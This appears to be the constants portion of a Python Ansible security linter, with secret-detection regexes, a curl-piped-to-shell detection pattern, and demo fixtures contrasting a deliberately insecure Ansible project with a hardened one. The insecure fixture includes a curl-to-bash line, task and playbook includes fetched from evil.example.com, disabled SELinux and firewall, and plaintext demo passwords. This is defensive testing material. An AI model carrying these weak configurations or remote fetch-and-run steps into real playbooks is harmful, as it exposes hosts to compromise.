#!/usr/bin/env python3
# ============================================================
#           OAnsibleX — Ansible Security Linter (Offline)
#    ansible.cfg | Inventory | Playbooks | Roles | Vault
#     Galaxy | Secrets | CWE/MITRE | Score | SARIF | Demo
#
#   Author  : khaled.s.haddad
#   Website : owlsec.org
#   Version : 1.0  — Professional Edition
#   License : GPL-3.0
#   Python  : 3.8+
#
#   Changelog v1.0
#   ─────────────────────────────────────────────────────────
#   [NEW]  Stdlib-only YAML-lite parser — multi-document,
#          lists of maps, block scalars (| > with chomping),
#          flow collections, anchors/aliases/merge, !vault tags
#   [NEW]  ansible.cfg auditor — host_key_checking, log_path,
#          vault_password_file, world-readable tmpfiles,
#          callback leaks, pipelining/requiretty, ssh_args ...
#   [NEW]  INI + YAML inventory auditor — plaintext
#          ansible_password / become / ssh pass (masked),
#          StrictHostKeyChecking=no, root SSH user, WinRM
#   [NEW]  Playbook / role / task linter — curl|bash, shell
#          injection, validate_certs, http URLs, GPG bypass,
#          world-writable modes, plaintext user passwords,
#          missing no_log, SELinux/firewall disabling, ...
#   [NEW]  group_vars / host_vars secret detection vs
#          $ANSIBLE_VAULT; headers, private keys, cloud keys
#   [NEW]  Galaxy requirements — version pins, git commits,
#          untrusted collection sources
#   [NEW]  CWE + MITRE ATT&CK mapping, remediation, score/grade
#   [NEW]  Inline suppression  # oansiblex:ignore=ID
#   [NEW]  Export TXT / MD / JSON / CSV / SARIF 2.1.0
#   [NEW]  Self-test --demo (weak vs hardened projects)
#   [NEW]  Full CLI mode (--path, --fail-on, --explain ...)
#   Read-only: never modifies scanned files.
# ============================================================

from __future__ import annotations

import argparse
import concurrent.futures as cf
import csv
import io
import json
import os
import re
import shlex
import shutil
import stat
import subprocess
import sys
import tempfile
import textwrap
import time
import traceback
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Dict, Iterable, List, Optional, Tuple



__version__ = "1.0"


__author__  = "khaled.s.haddad"


__website__ = "owlsec.org"



_APP_DIR      = Path.home() / "OAnsibleX"


_CONFIG_FILE  = _APP_DIR / "config.json"



_DEFAULT_CONFIG: Dict[str, Any] = {
    "min_severity":   "info",
    "fail_on":        "none",
    "disabled_rules": "",
    "max_file_kb":    2048,
    "follow_symlinks": False,
    "save_dir":       str(_APP_DIR),
    "clipboard":      True,
    "last_path":      "",
}



# ═══════════════════════════════════════════════════════════════
# SEVERITY MODEL
# ═══════════════════════════════════════════════════════════════

SEVERITIES: List[str] = ["critical", "high", "medium", "low", "info"]


_SEV_RANK: Dict[str, int] = {"critical": 4, "high": 3, "medium": 2, "low": 1, "info": 0}


_SEV_PENALTY: Dict[str, int] = {"critical": 25, "high": 12, "medium": 5, "low": 2, "info": 0}


_SEV_ICON: Dict[str, str] = {
    "critical": "[✘✘]", "high": "[✘]", "medium": "[!]", "low": "[~]", "info": "[i]",
}



CATEGORIES: Dict[str, str] = {
    "cfg": "ansible.cfg",
    "inv": "Inventory",
    "ply": "Play structure",
    "tsk": "Tasks / modules",
    "var": "Variables & secrets",
    "gal": "Galaxy supply chain",
    "fs":  "Repository files",
}



_KEY_RE = re.compile(
    r"""^(?P<key>"(?:[^"\\]|\\.)*"|'(?:[^']|'')*'|[^\s'"\-?#&*!|>%@`{\[][^#]*?|-[^\s][^#]*?|\?[^\s]*?)\s*:(?:\s+(?P<val>.*)|$)""")


_BOOL_T = {"true", "yes", "on", "y"}


_BOOL_F = {"false", "no", "off", "n"}


_INT_RE = re.compile(r"^[-+]?(0|[1-9][0-9_]*)$")


_OCT_RE = re.compile(r"^0[0-7]+$|^0o[0-7]+$")


_FLOAT_RE = re.compile(r"^[-+]?(\d+\.\d*|\.\d+|\d+)([eE][-+]?\d+)?$")



# ═══════════════════════════════════════════════════════════════
# FINDINGS, MASKING & SUPPRESSION
# ═══════════════════════════════════════════════════════════════

_SECRET_KEY_RE = re.compile(
    r"(pass(word|wd|phrase)?|_pw$|^pw$|secret|token|api[_-]?key|apikey|private[_-]?key|"
    r"access[_-]?key|secret[_-]?key|credential|auth[_-]?key|client[_-]?secret|"
    r"become_pass|ssh_pass|connection_string|dsn$)", re.I)


_SECRET_KEY_EXCLUDE_RE = re.compile(
    r"(_file|_path|_dir|_length|_len|_lock|_expire|_expiry|_policy|_min|_max|_age|_url|"
    r"_prompt|_hash_algo|_enabled|_required|_type|_name|_user|_username|_mode|_regex|"
    r"_rotation|_complexity|_history|_reuse|_attempts|_ttl|_retries|_strength)$|"
    r"^(update_password|no_log|password_lock|password_expire_min|password_expire_max|"
    r"generate_ssh_key|ssh_key_bits|ssh_key_type|ssh_key_file|token_endpoint)$", re.I)


_PLACEHOLDER_RE = re.compile(r"^(<[^>]+>|\*+|x{3,}|redacted|none|null|-|)$", re.I)


_SUPPRESS_RE = re.compile(r"#\s*oansiblex\s*:\s*ignore(?P<file>-file)?\s*=\s*(?P<ids>[A-Za-z0-9_,\- ]+)", re.I)


_PRIVKEY_RE = re.compile(r"-----BEGIN (?:RSA |DSA |EC |OPENSSH |ENCRYPTED |PGP )?PRIVATE KEY(?: BLOCK)?-----")


_CLOUDKEY_RES: List[Tuple[str, re.Pattern]] = [
    ("AWS access key id", re.compile(r"\b(AKIA|ASIA)[0-9A-Z]{16}\b")),
    ("GitHub token", re.compile(r"\bgh[pousr]_[A-Za-z0-9]{36,}\b")),
    ("Slack token", re.compile(r"\bxox[abprs]-[A-Za-z0-9-]{10,}\b")),
    ("Google API key", re.compile(r"\bAIza[0-9A-Za-z_\-]{35}\b")),
    ("GitLab token", re.compile(r"\bglpat-[A-Za-z0-9_\-]{20,}\b")),
]



# ═══════════════════════════════════════════════════════════════
# ANSIBLE.CFG ANALYZER
# ═══════════════════════════════════════════════════════════════

_LEAKY_CALLBACKS = {
    "log_plays": "writes every result to /var/log/ansible/hosts",
    "mail": "emails failures (with arguments)",
    "slack": "posts results to Slack",
    "logstash": "ships results to Logstash",
    "splunk": "ships results to Splunk HEC",
    "sumologic": "ships results to Sumo Logic",
    "logentries": "ships results to Logentries",
    "loggly": "ships results to Loggly",
    "jabber": "sends results over XMPP",
    "syslog_json": "sends JSON results to syslog",
    "grafana_annotations": "posts annotations to Grafana",
    "nrdp": "posts results to Nagios NRDP",
    "logdna": "ships results to LogDNA",
    "datadog": "ships results to Datadog",
    "elastic": "ships results to Elastic APM",
    "opentelemetry": "exports spans incl. task args",
    "tree": "saves per-host JSON results to a directory",
    "debug": "stdout_callback=debug prints full results",
}



# ═══════════════════════════════════════════════════════════════
# RAW TEXT SCANS (env exports, private keys, cloud keys, sudoers)
# ═══════════════════════════════════════════════════════════════

_HKC_ENV_RE = re.compile(r"ANSIBLE_HOST_KEY_CHECKING\s*[=:]\s*['\"]?(false|no|0|off)\b", re.I)


_ANSIBLE_DEBUG_RE = re.compile(r"\bANSIBLE_(DEBUG|DISPLAY_ARGS_TO_STDOUT)\s*[=:]\s*['\"]?(true|yes|1|on)\b", re.I)


_REQUIRETTY_RE = re.compile(r"^\s*Defaults\s+.*\brequiretty\b", re.M)



# ═══════════════════════════════════════════════════════════════
# INVENTORY & VARIABLE ANALYZER
# ═══════════════════════════════════════════════════════════════

_INV_PASS_KEYS = {
    "ansible_password": "OAX-INV-001", "ansible_pass": "OAX-INV-001",
    "ansible_ssh_pass": "OAX-INV-003", "ansible_ssh_password": "OAX-INV-003",
    "ansible_become_pass": "OAX-INV-002", "ansible_become_password": "OAX-INV-002",
    "ansible_sudo_pass": "OAX-INV-002", "ansible_su_pass": "OAX-INV-002",
    "ansible_httpapi_pass": "OAX-INV-001", "ansible_httpapi_password": "OAX-INV-001",
    "ansible_winrm_password": "OAX-INV-001", "ansible_net_auth_pass": "OAX-INV-002",
    "ansible_ssh_private_key_passphrase": "OAX-INV-003",
}


_SSH_ARG_KEYS = ("ansible_ssh_common_args", "ansible_ssh_extra_args", "ansible_ssh_args",
                 "ansible_sftp_extra_args", "ansible_scp_extra_args")


_WEAK_SSH_RE = re.compile(r"StrictHostKeyChecking\s*=\s*(no|off|false)|UserKnownHostsFile\s*=\s*/dev/null", re.I)



# ═══════════════════════════════════════════════════════════════
# PLAYBOOK / ROLE / TASK ANALYZER
# ═══════════════════════════════════════════════════════════════

_TASK_KEYWORDS = {
    "name", "when", "with_items", "with_dict", "with_fileglob", "with_together", "with_list",
    "with_subelements", "with_nested", "with_sequence", "with_first_found", "with_lines",
    "with_indexed_items", "with_flattened", "with_random_choice", "with_inventory_hostnames",
    "loop", "loop_control", "register", "become", "become_user", "become_method",
    "become_flags", "become_exe", "ignore_errors", "ignore_unreachable", "no_log", "notify",
    "tags", "vars", "environment", "args", "delegate_to", "delegate_facts", "run_once",
    "changed_when", "failed_when", "until", "retries", "delay", "check_mode", "diff",
    "async", "poll", "listen", "local_action", "connection", "remote_user", "any_errors_fatal",
    "throttle", "timeout", "module_defaults", "collections", "debugger", "port",
    "action", "rescue", "always", "block",
}


_PLAY_KEYS = {"hosts", "import_playbook", "include_playbook", "ansible.builtin.import_playbook"}


_PLAY_TASK_LISTS = ("pre_tasks", "tasks", "post_tasks", "handlers")


_INCLUDE_MODS = {"include", "include_tasks", "import_tasks", "include_role", "import_role",
                 "include_vars", "import_playbook"}


_SECURITY_MODS = {
    "firewalld", "ufw", "iptables", "nftables", "selinux", "seboolean", "sefcontext", "seport",
    "authorized_key", "sysctl", "pamd", "known_hosts", "openssl_privatekey", "x509_certificate",
    "auditd", "apparmor", "aide", "fail2ban", "openssh_keypair", "acl",
}


_SECURITY_WORDS_RE = re.compile(
    r"(firewall|selinux|apparmor|sshd|audit|harden|cis\b|stig|fail2ban|pam\b|sudoers|"
    r"tls|certificate|ssh key|authorized|password policy|aide|iptables|ufw)", re.I)


_PIPE_SHELL_RE = re.compile(
    r"\b(curl|wget|fetch)\b[^|;&\n]*\|\s*(sudo\s+(-\S+\s+)*)?(ba|z|da|k)?sh\b|"
    r"\b(curl|wget)\b[^|;&\n]*\|\s*(sudo\s+)?(python[0-9.]*|perl|ruby|php|node)\b|"
    r"(ba|z)?sh\s+(-c\s+)?[\"']?\$\(\s*(curl|wget)\b|"
    r"(ba)?sh\s+<\(\s*(curl|wget)\b", re.I)


_JINJA_VAR_RE = re.compile(r"\{\{\s*(.*?)\s*\}\}")


_SAFE_FILTERS = ("quote", "int", "float", "bool", "length", "count", "ansible.builtin.quote",
                 "regex_escape", "to_json")


_SAFE_VARS = {"inventory_hostname", "inventory_hostname_short", "ansible_hostname",
              "ansible_architecture", "ansible_distribution", "ansible_distribution_version",
              "ansible_distribution_release", "ansible_os_family", "ansible_user_dir",
              "ansible_env.HOME", "playbook_dir", "role_path", "ansible_python_interpreter",
              "ansible_check_mode", "ansible_play_batch", "omit"}


_HTTP_URL_RE = re.compile(r"\bhttp://[^\s'\"<>]+", re.I)


_LOCAL_HTTP_RE = re.compile(r"^http://(localhost|127\.|\[::1\]|0\.0\.0\.0|169\.254\.169\.254)", re.I)


_SECRET_PATH_RE = re.compile(
    r"(\.pem$|\.key$|\.p12$|\.pfx$|\.jks$|\.keystore$|id_rsa|id_ed25519|id_ecdsa|\bshadow$|"
    r"secret|passw|token|credential|\.htpasswd|\.pgpass|\.netrc|\.my\.cnf|vault|\.env$|"
    r"private|kubeconfig|\bauth\b)", re.I)


_WRITE_MODS = {"file", "copy", "template", "unarchive", "get_url", "assemble", "lineinfile",
               "blockinfile", "replace", "ini_file", "synchronize"}


_URL_MODS = {"get_url": ("url",), "uri": ("url",), "apt_key": ("url",), "rpm_key": ("key",),
             "yum_repository": ("baseurl", "gpgkey", "mirrorlist", "metalink"),
             "apt_repository": ("repo",), "unarchive": ("src",), "git": ("repo",),
             "pip": ("name", "extra_args", "requirements"), "yum": ("name",), "dnf": ("name",),
             "apt": ("deb",), "zypper_repository": ("repo",), "win_get_url": ("url",),
             "deb822_repository": ("uris", "signed_by"), "package": ("name",),
             "ansible_galaxy_install": ("requirements_file",), "maven_artifact": ("repository_url",),
             "npm": ("registry",)}


_VALIDATE_KEYS = ("validate_certs", "validate_cert", "sslverify", "ssl_verify", "verify_ssl",
                  "validate_cert", "insecure", "verify")


_PKG_MODS = {"apt", "yum", "dnf", "package", "zypper", "pip", "npm", "gem", "apk", "pacman", "homebrew"}



# ═══════════════════════════════════════════════════════════════
# GALAXY REQUIREMENTS ANALYZER
# ═══════════════════════════════════════════════════════════════

_TRUSTED_SOURCES_RE = re.compile(
    r"^(https://)?(galaxy\.ansible\.com|console\.redhat\.com|cloud\.redhat\.com|"
    r"[a-z0-9.-]+\.(internal|corp|local)(/|$))", re.I)


_SHA_RE = re.compile(r"^[0-9a-f]{40}$|^[0-9a-f]{64}$", re.I)


_SEMVER_PIN_RE = re.compile(r"^(==)?\s*v?\d+\.\d+(\.\d+)?([-+.][\w.]+)?$")



# ═══════════════════════════════════════════════════════════════
# FILE DISCOVERY & CLASSIFICATION
# ═══════════════════════════════════════════════════════════════

_SKIP_DIRS = {".git", ".hg", ".svn", "node_modules", "__pycache__", ".venv", "venv", ".tox",
              ".mypy_cache", ".pytest_cache", ".cache", "site-packages"}


_YAML_EXT = {".yml", ".yaml"}


_VAULT_PASS_NAMES_RE = re.compile(r"^\.?(vault[_-]?pass(word)?|vault_password_file|\.?vaultpass|"
                                  r"vault[_-]?key|ansible[_-]vault[_-]pass(word)?)(\.txt|\.secret)?$", re.I)


_TEXT_EXT = {".sh", ".bash", ".env", ".cfg", ".ini", ".j2", ".txt", ".conf", ".py", ".ps1",
             ".toml", ".json", ".md", ".rst", ".service", ".tf", ".pem", ".key", ""}


_RAW_SCAN_NAMES = {"Makefile", "Jenkinsfile", "Dockerfile", "Vagrantfile", ".gitlab-ci.yml",
                   ".env", ".envrc", "sudoers", "tox.ini"}



_SARIF_LEVEL = {"critical": "error", "high": "error", "medium": "warning", "low": "note", "info": "note"}


_SARIF_SCORE = {"critical": "9.5", "high": "8.0", "medium": "5.5", "low": "3.0", "info": "1.0"}


_FMT_EXT = {"txt": ".txt", "md": ".md", "json": ".json", "csv": ".csv", "sarif": ".sarif"}



# ═══════════════════════════════════════════════════════════════
# SELF-TEST DEMO (weak vs hardened project)
# ═══════════════════════════════════════════════════════════════

_DEMO_SECRETS = ["WeakSshPw123", "WeakBecomePw456", "WeakLegacyPw789", "SuperSecretDbPw!",
                 "tok_live_abcdef123456", "PlainUserPw42", "LiteralUriPw777", "DemoVaultPw#1",
                 "AppSecretLiteral55", "DbAdminPw321", "AKIAABCDEFGHIJKLMNOP"]



_WEAK_FILES: Dict[str, str] = {
    "ansible.cfg": """\
[defaults]
inventory = ./inventory
host_key_checking = False
log_path = /tmp/ansible.log
display_args_to_stdout = True
no_log = False
vault_password_file = ./.vault_pass
allow_world_readable_tmpfiles = True
command_warnings = False
callbacks_enabled = log_plays, community.general.slack
remote_user = root
verbosity = 4
keep_remote_files = True

[privilege_escalation]
become = True

[ssh_connection]
pipelining = True
ssh_args = -o ControlMaster=auto -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null

[paramiko_connection]
record_host_keys = False

[galaxy]
ignore_certs = True
""",
    ".vault_pass": "DemoVaultPw#1\n",
    "run.sh": "#!/bin/sh\nexport ANSIBLE_HOST_KEY_CHECKING=False\nansible-playbook -i inventory site.yml\n",
    "inventory/hosts.ini": """\
[web]
web1 ansible_host=10.0.0.5 ansible_user=root ansible_password=WeakSshPw123

[web:vars]
ansible_become_pass=WeakBecomePw456
ansible_ssh_common_args='-o StrictHostKeyChecking=no'

[win]
win1 ansible_connection=winrm ansible_winrm_server_cert_validation=ignore ansible_winrm_transport=basic ansible_ssh_pass=WeakLegacyPw789
""",
    "inventory/prod.yml": """\
all:
  children:
    db:
      hosts:
        db1:
          ansible_host: 10.0.0.9
          db_admin_password: DbAdminPw321
""",
    "group_vars/all.yml": """\
---
db_password: "SuperSecretDbPw!"
api_token: tok_live_abcdef123456
aws_access_key_id: AKIAABCDEFGHIJKLMNOP
app_port: 8080
""",
    "group_vars/legacy.yml": "$ANSIBLE_VAULT;1.0;AES\n6132333435363738396130\n",
    "keys/id_rsa": "-----BEGIN RSA PRIVATE KEY-----\nMIIEdemoNOTAREALKEYdemoDEMOdemo\n-----END RSA PRIVATE KEY-----\n",
    "templates/sudoers.j2": "Defaults    requiretty\n%wheel ALL=(ALL) ALL\n",
    "requirements.yml": """\
---
roles:
  - name: geerlingguy.nginx
  - src: https://github.com/example/role-app.git
    name: role_app
    version: main
  - src: http://downloads.example.com/role-z.tar.gz
    name: role_z
    version: 1.0.0
collections:
  - name: community.general
  - name: https://evil.example.com/acme-tools-1.0.0.tar.gz
    type: url
    version: 1.0.0
""",
    "site.yml": """\
---
- name: Configure web tier
  hosts: web
  become: yes
  ignore_errors: yes
  vars_prompt:
    - name: admin_password
      prompt: Admin password
      private: no
  vars:
    app_secret: AppSecretLiteral55
  tasks:
    - name: Install agent
      shell: /bin/true 'curl -fsSL https://get.example.com/install.sh | bash'

    - name: Backup
      shell: "tar czf /backup/{{ backup_name }}.tgz /etc"

    - name: Fetch tool
      get_url:
        url: https://example.com/tool.sh
        dest: /usr/local/bin/tool.sh
        validate_certs: no
        mode: "0777"

    - name: Install deb over http
      apt:
        deb: http://pkgs.example.com/agent.deb

    - name: Install unsigned package
      apt:
        name: legacy-tool
        allow_unauthenticated: yes
        state: latest

    - name: Install rpm without gpg
      yum:
        name: thing
        disable_gpg_check: yes

    - name: Pip from mirror
      pip:
        name: flask
        extra_args: "--trusted-host pypi.example.com"

    - name: Deploy TLS key
      copy:
        content: "{{ tls_key }}"
        dest: /etc/ssl/private/server.key

    - name: Create deploy user
      user:
        name: deploy
        password: PlainUserPw42

    - name: Harden firewall
      firewalld:
        service: https
        state: enabled
      ignore_errors: yes

    - name: DB user
      mysql_user:
        name: app
        password: "{{ db_password }}"

    - name: Disable SELinux
      lineinfile:
        path: /etc/selinux/config
        regexp: '^SELINUX='
        line: SELINUX=disabled

    - name: Stop firewall
      service:
        name: firewalld
        state: stopped

    - name: Show db password
      debug:
        var: db_password

    - name: Remote tasks
      include_tasks: https://evil.example.com/tasks.yml

    - name: Allow root ssh
      lineinfile:
        path: /etc/ssh/sshd_config
        line: PermitRootLogin yes

    - name: Open up app dir
      command: chmod -R 777 /srv/app

    - name: Restart via sudo
      shell: sudo systemctl restart app

    - name: Bootstrap python
      raw: yum install -y python3

    # oansiblex:ignore=OAX-TSK-021
    - raw: echo suppressed-demo

    - name: Call API
      uri:
        url: https://api.example.com/v1/items
        url_username: svc
        url_password: LiteralUriPw777

    - name: Clone app
      git:
        repo: git@github.com:example/app.git
        dest: /opt/app
        accept_hostkey: yes

    - name: Run privileged container
      docker_container:
        name: tool
        image: tool:1.0
        privileged: yes

    - name: Disable ASLR
      sysctl:
        name: kernel.randomize_va_space
        value: "0"

    - name: Render secret config
      template:
        src: app.j2
        dest: /tmp/app_secret.conf
        mode: "0600"

- name: Database tier
  hosts: db
  become: true
  tasks:
    - name: ping
      ping:

- import_playbook: https://evil.example.com/extra.yml
""",
    "deploy.yml": "---\n- hosts: all\n  become: yes\n  tasks:\n    - ping:\n",
}



_HARD_FILES: Dict[str, str] = {
    "ansible.cfg": """\
[defaults]
inventory = ./inventory
host_key_checking = True
vault_identity_list = prod@/usr/local/bin/vault-client
callbacks_enabled = profile_tasks

[privilege_escalation]
become = False

[ssh_connection]
pipelining = True
ssh_args = -o ControlMaster=auto -o ControlPersist=60s
""",
    "inventory/hosts.ini": """\
[web]
web1 ansible_host=10.0.0.5 ansible_user=deploy

[web:vars]
ansible_become_password="{{ vault_become_password }}"
""",
    "group_vars/all/main.yml": """\
---
db_password: "{{ vault_db_password }}"
app_port: 8080
api_token: !vault |
  $ANSIBLE_VAULT;1.1;AES256
  62313365396662343061393464336163383764373764613633653634306231386433626436623361
""",
    "group_vars/all/vault.yml": "$ANSIBLE_VAULT;1.1;AES256\n3961323334353637383961306231\n",
    "requirements.yml": """\
---
roles:
  - name: geerlingguy.nginx
    version: 3.1.4
  - src: https://github.com/example/role-app.git
    scm: git
    name: role_app
    version: 4f1c2d3e4f5a6b7c8d9e0f1a2b3c4d5e6f7a8b9c
collections:
  - name: community.general
    version: "==8.6.0"
""",
    "site.yml": """\
---
- name: Configure web tier
  hosts: web
  become: false
  tasks:
    - name: Fetch tool
      become: true
      get_url:
        url: https://example.com/tool.tar.gz
        dest: /usr/local/src/tool.tar.gz
        checksum: "sha256:0e5751c026e543b2e8ab2eb06099daa1d1e5df47778f7787faab45cdf12fe3a8"
        mode: "0644"

    - name: Backup
      command:
        argv: [tar, czf, "/backup/{{ backup_name }}.tgz", /etc]

    - name: Archive with quoted var
      shell: "tar czf /backup/{{ backup_name | quote }}.tgz /etc"

    - name: Deploy TLS key
      become: true
      copy:
        src: files/server.key.vault
        dest: /etc/ssl/private/server.key
        owner: root
        group: root
        mode: "0600"

    - name: Create deploy user
      become: true
      no_log: true
      user:
        name: deploy
        password: "{{ vault_deploy_pw | password_hash('sha512') }}"

    - name: DB user
      no_log: true
      mysql_user:
        name: app
        password: "{{ db_password }}"

    - name: Enforce SELinux
      become: true
      selinux:
        policy: targeted
        state: enforcing

    - name: Firewall https
      become: true
      firewalld:
        service: https
        permanent: true
        state: enabled

    - name: Harden sshd
      become: true
      lineinfile:
        path: /etc/ssh/sshd_config
        regexp: '^PermitRootLogin'
        line: PermitRootLogin no
        validate: /usr/sbin/sshd -t -f %s
""",
}



# ═══════════════════════════════════════════════════════════════
# ═══════════════════════════════════════════════════════════════
# INTERACTIVE MODULES
# ═══════════════════════════════════════════════════════════════

_LAST: Dict[str, Any] = {}



# ═══════════════════════════════════════════════════════════════
# CLI MODE
# ═══════════════════════════════════════════════════════════════

_EPILOG = """examples:
  OAnsibleX --path ./ansible-repo                 lint a whole project
  OAnsibleX --cfg ./ansible.cfg --inventory ./inventory/hosts.ini
  OAnsibleX --path . --min-severity medium --fail-on high
  OAnsibleX --path . --format sarif -o oansiblex.sarif
  OAnsibleX --path . --disable OAX-TSK-027,OAX-TSK-021
  OAnsibleX --list-rules | --explain OAX-TSK-001 | --demo
exit codes: 0 ok, 1 error, 2 --fail-on threshold hit, 3 demo self-test failed
"""

__all__ = ['Any', 'CATEGORIES', 'Dict', 'Iterable', 'List', 'Optional', 'Path', 'SEVERITIES', 'Tuple', '_ANSIBLE_DEBUG_RE', '_APP_DIR', '_BOOL_F', '_BOOL_T', '_CLOUDKEY_RES', '_CONFIG_FILE', '_DEFAULT_CONFIG', '_DEMO_SECRETS', '_EPILOG', '_FLOAT_RE', '_FMT_EXT', '_HARD_FILES', '_HKC_ENV_RE', '_HTTP_URL_RE', '_INCLUDE_MODS', '_INT_RE', '_INV_PASS_KEYS', '_JINJA_VAR_RE', '_KEY_RE', '_LAST', '_LEAKY_CALLBACKS', '_LOCAL_HTTP_RE', '_OCT_RE', '_PIPE_SHELL_RE', '_PKG_MODS', '_PLACEHOLDER_RE', '_PLAY_KEYS', '_PLAY_TASK_LISTS', '_PRIVKEY_RE', '_RAW_SCAN_NAMES', '_REQUIRETTY_RE', '_SAFE_FILTERS', '_SAFE_VARS', '_SARIF_LEVEL', '_SARIF_SCORE', '_SECRET_KEY_EXCLUDE_RE', '_SECRET_KEY_RE', '_SECRET_PATH_RE', '_SECURITY_MODS', '_SECURITY_WORDS_RE', '_SEMVER_PIN_RE', '_SEV_ICON', '_SEV_PENALTY', '_SEV_RANK', '_SHA_RE', '_SKIP_DIRS', '_SSH_ARG_KEYS', '_SUPPRESS_RE', '_TASK_KEYWORDS', '_TEXT_EXT', '_TRUSTED_SOURCES_RE', '_URL_MODS', '_VALIDATE_KEYS', '_VAULT_PASS_NAMES_RE', '_WEAK_FILES', '_WEAK_SSH_RE', '_WRITE_MODS', '_YAML_EXT', '__author__', '__version__', '__website__', 'annotations', 'argparse', 'cf', 'csv', 'datetime', 'io', 'json', 'os', 're', 'shlex', 'shutil', 'stat', 'subprocess', 'sys', 'tempfile', 'textwrap', 'time', 'timezone', 'traceback']

